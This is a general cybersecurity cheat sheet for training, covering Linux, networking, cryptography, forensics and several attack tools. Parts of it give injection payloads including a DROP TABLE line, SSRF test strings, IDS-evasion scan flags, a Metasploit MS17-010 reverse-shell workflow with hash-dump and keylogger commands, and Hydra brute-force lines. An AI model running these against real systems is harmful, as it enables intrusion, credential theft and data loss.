# Cybersecurity Cheat Sheet

A quick reference for cybersecurity commands, tools, and concepts.

---

## LINUX BASICS

```bash
# File operations
ls -la                    # List all files with details
cd /path/to/dir           # Change directory
pwd                       # Print working directory
cp file1 file2            # Copy file
mv file1 /new/path        # Move/rename file
rm file                   # Delete file
rm -rf dir                # Delete directory recursively (dangerous!)
mkdir dir                 # Create directory
touch file                # Create empty file
cat file                  # Display file content
less file                 # View file with pagination
head -n 20 file           # Show first 20 lines
tail -n 20 file           # Show last 20 lines
tail -f file              # Follow file (live updates)

# Permissions
chmod 755 file            # Set permissions (rwxr-xr-x)
chmod +x script.sh        # Make executable
chown user:group file     # Change owner
umask                     # View default permissions

# Process management
ps aux                    # List all processes
top                       # Live process viewer
htop                      # Enhanced top (install first)
kill -9 PID               # Force kill process
kill -15 PID              # Graceful kill
kill -2 PID               # SIGINT (Ctrl+C)

# Network
ip a                      # Show IP addresses
ip route                  # Show routing table
ss -tuln                  # Show listening ports
netstat -tuln             # Alternative to ss
ping 8.8.8.8              # Test connectivity
traceroute 8.8.8.8        # Trace network path
nslookup google.com       # DNS lookup
dig google.com            # Detailed DNS lookup
host google.com           # Simple DNS lookup

# User management
whoami                    # Current user
id                        # User ID and groups
sudo command              # Run as root
useradd username          # Create user
passwd username           # Change password
su username               # Switch user

# File searching
find / -name "*.txt"      # Find files by name
grep "pattern" file       # Search in file
grep -r "pattern" /dir    # Recursive search
grep -v "exclude" file    # Invert match
grep -i "case" file       # Case-insensitive
locate filename           # Fast file search (uses database)

# Compression
tar -czf archive.tar.gz dir/    # Create tar.gz
tar -xzf archive.tar.gz         # Extract tar.gz
zip -r archive.zip dir/         # Create zip
unzip archive.zip               # Extract zip
```

---

## NETWORKING

### OSI Model (7 Layers)
```
7 - Application  (HTTP, FTP, SMTP)
6 - Presentation (SSL/TLS, encoding)
5 - Session      (NetBIOS, RPC)
4 - Transport    (TCP, UDP)
3 - Network      (IP, ICMP, routing)
2 - Data Link    (MAC, Ethernet, ARP)
1 - Physical     (Cables, radio, signals)
```

### TCP/IP Model (4 Layers)
```
4 - Application  (HTTP, DNS, SSH, FTP)
3 - Transport    (TCP, UDP)
2 - Internet     (IP, ICMP, ARP)
1 - Network Access (Ethernet, WiFi)
```

### Common Ports
```
20/21  - FTP
22     - SSH
23     - Telnet
25     - SMTP
53     - DNS
80     - HTTP
110    - POP3
143    - IMAP
443    - HTTPS
445    - SMB
993    - IMAPS
3389   - RDP
8080   - HTTP Proxy/Alt
8443   - HTTPS Alt
```

### TCP Handshake
```
SYN →
    ← SYN-ACK
ACK →       (Connection established)
FIN →       (Close)
    ← FIN-ACK
ACK →       (Connection closed)
```

### Subnetting Cheat Sheet
```
CIDR    Subnet Mask      Hosts
/32     255.255.255.255  1
/30     255.255.255.252  2
/29     255.255.255.248  6
/28     255.255.255.240  14
/27     255.255.255.224  30
/26     255.255.255.192  62
/25     255.255.255.128  126
/24     255.255.255.0    254
/23     255.255.254.0    510
/22     255.255.252.0    1022
/21     255.255.248.0    2046
/20     255.255.240.0    4094
/16     255.255.0.0      65534
/8      255.0.0.0        16777214
```

---

## NMAP

```bash
# Basic scans
nmap 192.168.1.1                      # Scan single host
nmap 192.168.1.0/24                   # Scan subnet
nmap -iL hosts.txt                    # Scan from file
nmap 192.168.1.1-100                  # Scan range

# Scan types
nmap -sS 192.168.1.1                  # SYN scan (stealth)
nmap -sT 192.168.1.1                  # TCP connect scan
nmap -sU 192.168.1.1                  # UDP scan
nmap -sA 192.168.1.1                  # ACK scan (firewall detection)
nmap -sW 192.168.1.1                  # Window scan
nmap -sN 192.168.1.1                  # Null scan
nmap -sF 192.168.1.1                  # FIN scan
nmap -sX 192.168.1.1                  # Xmas scan

# Service/version detection
nmap -sV 192.168.1.1                  # Version detection
nmap -sV --version-intensity 5        # Aggressive version detection
nmap -A 192.168.1.1                   # Aggressive (OS + version + scripts)

# OS detection
nmap -O 192.168.1.1                   # OS detection
nmap -O --osscan-guess 192.168.1.1    # Guess OS aggressively

# Port specification
nmap -p 80,443,8080 192.168.1.1       # Specific ports
nmap -p 1-1000 192.168.1.1            # Port range
nmap -p- 192.168.1.1                  # All ports (65535)
nmap --top-ports 100 192.168.1.1      # Top 100 ports

# Scripts
nmap -sC 192.168.1.1                  # Default scripts
nmap --script=http-enum 192.168.1.1   # HTTP enumeration
nmap --script=vuln 192.168.1.1        # Vulnerability scan

# Output
nmap -oN scan.txt 192.168.1.1         # Normal output
nmap -oX scan.xml 192.168.1.1         # XML output
nmap -oG scan.grep 192.168.1.1        # Grepable output

# Evasion
nmap -f 192.168.1.1                   # Fragment packets
nmap -D RND:10 192.168.1.1            # Decoy scan
nmap --source-port 53 192.168.1.1     # Spoof source port
nmap -T1 192.168.1.1                  # Slow speed (evade IDS)
```

---

## WIRESHARK / TCPDUMP

```bash
# tcpdump basics
tcpdump -i eth0                       # Capture on interface
tcpdump -i eth0 -w capture.pcap       # Write to file
tcpdump -r capture.pcap               # Read from file
tcpdump -n                            # Don't resolve DNS
tcpdump -nn                           # Don't resolve ports or DNS
tcpdump -X                            # Hex + ASCII output
tcpdump -A                            # ASCII output only
tcpdump -c 100                        # Capture 100 packets

# Filters
tcpdump host 192.168.1.1             # Traffic to/from host
tcpdump src 192.168.1.1              # Source host
tcpdump dst 192.168.1.1              # Destination host
tcpdump port 80                      # Port 80 traffic
tcpdump src port 443                  # Source port 443
tcpdump tcp                           # TCP only
tcpdump udp                           # UDP only
tcpdump icmp                          # ICMP only
tcpdump "tcp[tcpflags] & tcp-syn != 0"  # SYN packets
tcpdump "tcp[tcpflags] & tcp-rst != 0"  # RST packets

# Wireshark display filters (in GUI)
ip.addr == 192.168.1.1
tcp.port == 80
http.request
tls.handshake.type == 1
dns.qry.name contains "google"
!arp
frame contains "password"
```

---

## CRYPTOGRAPHY

### Symmetric Encryption (same key for encrypt/decrypt)
```
AES      - Advanced Encryption Standard (current standard)
DES      - Data Encryption Standard (broken, obsolete)
3DES     - Triple DES (deprecated)
Blowfish - Fast, older
ChaCha20 - Modern stream cipher

AES Key sizes: 128, 192, 256 bits
AES Modes: ECB (avoid), CBC, GCM (recommended), CTR
```

### Asymmetric Encryption (public/private key pair)
```
RSA      - Most common (2048+ bit keys recommended)
ECC      - Elliptic Curve Cryptography (smaller keys)
DSA      - Digital Signature Algorithm
Diffie-Hellman - Key exchange

RSA key sizes: 2048, 4096 bits
ECC: 256-bit ≈ RSA 3072-bit security
```

### Hashing (one-way, no key)
```
MD5      - 128 bits (BROKEN, do not use)
SHA-1    - 160 bits (BROKEN, deprecated)
SHA-256  - 256 bits (current standard)
SHA-3    - Latest standard
bcrypt   - Password hashing (slow, salted)
scrypt   - Password hashing (memory-hard)
argon2   - Modern password hashing (recommended)
```

### Common OpenSSL Commands
```bash
# Generate RSA key pair
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem

# Generate self-signed cert
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365

# Encrypt/decrypt with AES
openssl enc -aes-256-cbc -salt -in plain.txt -out encrypted.enc
openssl enc -d -aes-256-cbc -in encrypted.enc -out plain.txt

# Hash a file
openssl dgst -sha256 file.txt
sha256sum file.txt

# Base64
echo "hello" | base64
echo "aGVsbG8=" | base64 -d
```

---

## WEB SECURITY - OWASP TOP 10

### 1. Broken Access Control
```
Check: IDOR (Insecure Direct Object Reference), privilege escalation
Test: /user/1 -> try /user/2, modify role parameters
```

### 2. Cryptographic Failures
```
Check: Weak encryption, exposed passwords, HTTP vs HTTPS
Test: Look for sensitive data in URLs, cookies, responses
```

### 3. Injection
```
SQLi: ' OR 1=1 --, '; DROP TABLE users; --
XSS: <script>alert('XSS')</script>, <img src=x onerror=alert(1)>
Command: ; ls -la, | whoami, $(whoami)
```

### 4. Insecure Design
```
Check: Missing rate limiting, weak MFA, insecure password policies
```

### 5. Security Misconfiguration
```
Check: Default credentials, directory listing, verbose errors
```

### 6. Vulnerable Components
```
Check: Outdated libraries, known CVEs
```

### 7. Authentication Failures
```
Check: Weak passwords, no MFA, session fixation
```

### 8. Data Integrity Failures
```
Check: Unsigned software, insecure deserialization
```

### 9. Logging & Monitoring Failures
```
Check: No logging, no alerts, insufficient incident response
```

### 10. SSRF (Server-Side Request Forgery)
```
Test: file:///etc/passwd, http://169.254.169.254 (cloud metadata)
```

---

## BURP SUITE

```
# Common usage
Proxy - Intercept HTTP/HTTPS traffic
Repeater - Resend/modify requests
Intruder - Brute force, fuzzing
Decoder - URL, Base64, hex encode/decode
Sequencer - Session token analysis
Comparer - Compare requests/responses

# Shortcuts
Ctrl+R     - Send to Repeater
Ctrl+I     - Send to Intruder
Ctrl+Shift+B - Base64 encode
Ctrl+Shift+U - URL encode
Forward    - Forward intercepted request
Drop       - Drop intercepted request
Intercept On/Off - Toggle interception
```

---

## METASPLOIT

```bash
msfconsole                          # Start Metasploit

# Basic commands
help                                # Show help
search smb                          # Search for module
use exploit/windows/smb/ms17_010   # Use exploit
info                                # Show module info
show options                         # Show required options
set RHOSTS 192.168.1.100            # Set target
set LHOST 192.168.1.50             # Set local IP
set PAYLOAD windows/meterpreter/reverse_tcp  # Set payload
check                               # Check if target is vulnerable
exploit                             # Run exploit
run                                 # Same as exploit
sessions -l                         # List active sessions
sessions -i 1                       # Interact with session

# Meterpreter commands
sysinfo                             # System info
getuid                              # Current user
shell                               # Open system shell
upload /local/file /remote/path     # Upload file
download /remote/file /local/path   # Download file
screenshot                          # Take screenshot
hashdump                            # Dump password hashes
keyscan_start                       # Start keylogger
keyscan_dump                        # Dump keystrokes
background                          # Background session
migrate -N svchost.exe              # Migrate to process
getsystem                           # Attempt privilege escalation
```

---

## PASSWORD CRACKING

```bash
# John the Ripper
john hash.txt                       # Crack hashes
john --wordlist=rockyou.txt hash.txt # Wordlist attack
john --show hash.txt                # Show cracked passwords

# Hashcat
hashcat -m 0 hash.txt rockyou.txt   # MD5 cracking
hashcat -m 1000 hash.txt rockyou.txt # NTLM cracking
hashcat -m 3200 hash.txt rockyou.txt # bcrypt cracking

# Wordlists (common locations)
/usr/share/wordlists/rockyou.txt.gz
/usr/share/wordlists/dirb/common.txt
/usr/share/seclists/

# Hydra (online brute force)
hydra -l admin -P passwords.txt ssh://192.168.1.100
hydra -L users.txt -P passwords.txt ftp://192.168.1.100
hydra -l admin -P passwords.txt http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid"
```

---

## FORENSICS

```bash
# Disk imaging
dd if=/dev/sda of=disk.img bs=4M     # Create disk image
dd if=/dev/sda bs=4M | gzip > disk.img.gz  # Compressed

# File analysis
file suspect.exe                     # Determine file type
strings suspect.bin | less           # Extract strings
hexdump -C suspect.bin | head        # Hex view
binwalk firmware.bin                 # Analyze firmware

# Network forensics
tshark -r capture.pcap -Y "http.request"  # Extract HTTP requests
tshark -r capture.pcap -T fields -e ip.src -e ip.dst  # IP addresses

# Memory forensics (volatility)
volatility -f memory.dump imageinfo
volatility -f memory.dump --profile=Win10x64 pslist
volatility -f memory.dump --profile=Win10x64 netscan
volatility -f memory.dump --profile=Win10x64 cmdscan
```

---

## COMMON ATTACK TYPES

```
Phishing       - Deceptive emails to steal credentials
MITM           - Man-in-the-middle interception
DoS/DDoS       - Denial of Service
SQL Injection  - Database manipulation
XSS            - Cross-Site Scripting
CSRF           - Cross-Site Request Forgery
RCE            - Remote Code Execution
PrivEsc        - Privilege Escalation
Lateral Movement - Moving through network
Pivot          - Using compromised host to reach others
Social Engineering - Manipulating people
Brute Force    - Trying many passwords
Dictionary Attack - Using wordlists
Rainbow Table  - Precomputed hash lookup
```

---

## COMPLIANCE & FRAMEWORKS

```
NIST CSF       - Identify, Protect, Detect, Respond, Recover
ISO 27001      - Information Security Management System
PCI DSS        - Payment Card Industry Data Security Standard
HIPAA          - Health Insurance Portability and Accountability Act
GDPR           - General Data Protection Regulation
SOC 2          - Service Organization Control (Type 1 & 2)
CIS Controls   - Center for Internet Security controls
MITRE ATT&CK   - Adversary tactics and techniques
```

---

## GLOSSARY

| Term | Definition |
|------|------------|
| **CIA Triad** | Confidentiality, Integrity, Availability |
| **AAA** | Authentication, Authorization, Accounting |
| **IOC** | Indicator of Compromise |
| **TTP** | Tactics, Techniques, Procedures |
| **APT** | Advanced Persistent Threat |
| **CVE** | Common Vulnerabilities and Exposures |
| **CVSS** | Common Vulnerability Scoring System |
| **IDS/IPS** | Intrusion Detection/Prevention System |
| **SIEM** | Security Information and Event Management |
| **SOC** | Security Operations Center |
| **SOAR** | Security Orchestration, Automation, Response |
| **MFA** | Multi-Factor Authentication |
| **SSO** | Single Sign-On |
| **VPN** | Virtual Private Network |
| **DLP** | Data Loss Prevention |
| **EDR** | Endpoint Detection and Response |
| **XDR** | Extended Detection and Response |
| **ZTA** | Zero Trust Architecture |
| **SASE** | Secure Access Service Edge |

---

*Print this cheat sheet and keep it nearby while practicing!*
